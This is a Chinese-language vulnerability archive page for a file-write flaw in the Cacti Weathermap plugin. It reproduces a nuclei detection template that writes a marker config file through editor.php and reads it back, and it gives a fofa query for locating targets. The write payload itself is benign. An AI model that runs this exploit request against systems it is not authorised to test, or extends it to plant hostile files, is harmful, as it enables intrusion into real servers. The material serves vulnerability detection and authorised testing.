---
title: 'cacti-weathermap-file-write: Cacti Weathermap File Write'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Cacti Weathermap
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cacti-weathermap-file-write.yaml
biupoc_url: https://poc.biu.life/ti/0uJaACBeUmLeV2NRHc2EsKUjwaVbcFopZCEUOqWdhonjNMCd24GenYdKMyZEP0Z0KHx6UEqccRTUyOM0xwwdpoWWGg
references:
- https://github.com/chaitin/xray/blob/master/pocs/cacti-weathermap-file-write.yml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cacti-weathermap-file-write.yaml
- https://s4e.io/tools/cacti-weathermap-arbitrary-file-write
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Cacti_Weathermap_File_Write.json
- https://masterxsec.github.io/2018/04/09/CactiEZ-weathermap%E6%8F%92%E4%BB%B6%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99%E5%85%A5/
- https://www.exploit-db.com/exploits/26125
- https://gist.github.com/gerry/d977490319a474b9d777538452018b54
- https://support.alertlogic.com/hc/en-us/articles/360034495491-Web-Server-Weathermap-Cacti-Plugin-set-node-properties-Remote-Code-Execution
---

# cacti-weathermap-file-write: Cacti Weathermap File Write

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0uJaACBeUmLeV2NRHc2EsKUjwaVbcFopZCEUOqWdhonjNMCd24GenYdKMyZEP0Z0KHx6UEqccRTUyOM0xwwdpoWWGg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cacti Weathermap
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cacti Weathermap 存在文件写入漏洞，攻击者可利用漏洞写入任意文件。fofa: title="Cacti"

## PoC

```yaml
id: cacti-weathermap-file-write

info:
  name: Cacti Weathermap File Write
  author: pikpikcu
  severity: medium
  description: Cacti Weathermap (a plugin for Cacti, an open-source network monitoring and graphing tool) is vulnerable to file write.
  metadata:
    max-request: 2
  tags: injection,cacti,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/plugins/weathermap/editor.php?plug=0&mapname=poc.conf&action=set_map_properties&param=&param2=&debug=existing&node_name=&node_x=&node_y=&node_new_name=&node_label=&node_infourl=&node_hover=&node_iconfilename=--NONE--&link_name=&link_bandwidth_in=&link_bandwidth_out=&link_target=&link_width=&link_infourl=&link_hover=&map_title=46ea1712d4b13b55b3f680cc5b8b54e8&map_legend=Traffic+Load&map_stamp=Created:+%b+%d+%Y+%H:%M:%S&map_linkdefaultwidth=7"

  - method: GET
    path:
      - "{{BaseURL}}/plugins/weathermap/configs/poc.conf"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "TITLE 46ea1712d4b13b55b3f680cc5b8b54e8"
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a0156cbc47f78e3482366a109bc3b3c96ab454fa21a5e51edcef11b6b5846b340221009be5e4e679cbd5d01d954f2aee9e86dc6b4a73fc2821cee7e15750dc79a4acca:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cacti-weathermap-file-write-cacti-weathermap-file-write.yaml`](../../pocs/2025/2025_cacti-weathermap-file-write-cacti-weathermap-file-write.yaml)


## 参考链接

- https://github.com/chaitin/xray/blob/master/pocs/cacti-weathermap-file-write.yml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cacti-weathermap-file-write.yaml
- https://s4e.io/tools/cacti-weathermap-arbitrary-file-write
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Cacti_Weathermap_File_Write.json
- https://masterxsec.github.io/2018/04/09/CactiEZ-weathermap%E6%8F%92%E4%BB%B6%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99%E5%85%A5/
- https://www.exploit-db.com/exploits/26125
- https://gist.github.com/gerry/d977490319a474b9d777538452018b54
- https://support.alertlogic.com/hc/en-us/articles/360034495491-Web-Server-Weathermap-Cacti-Plugin-set-node-properties-Remote-Code-Execution
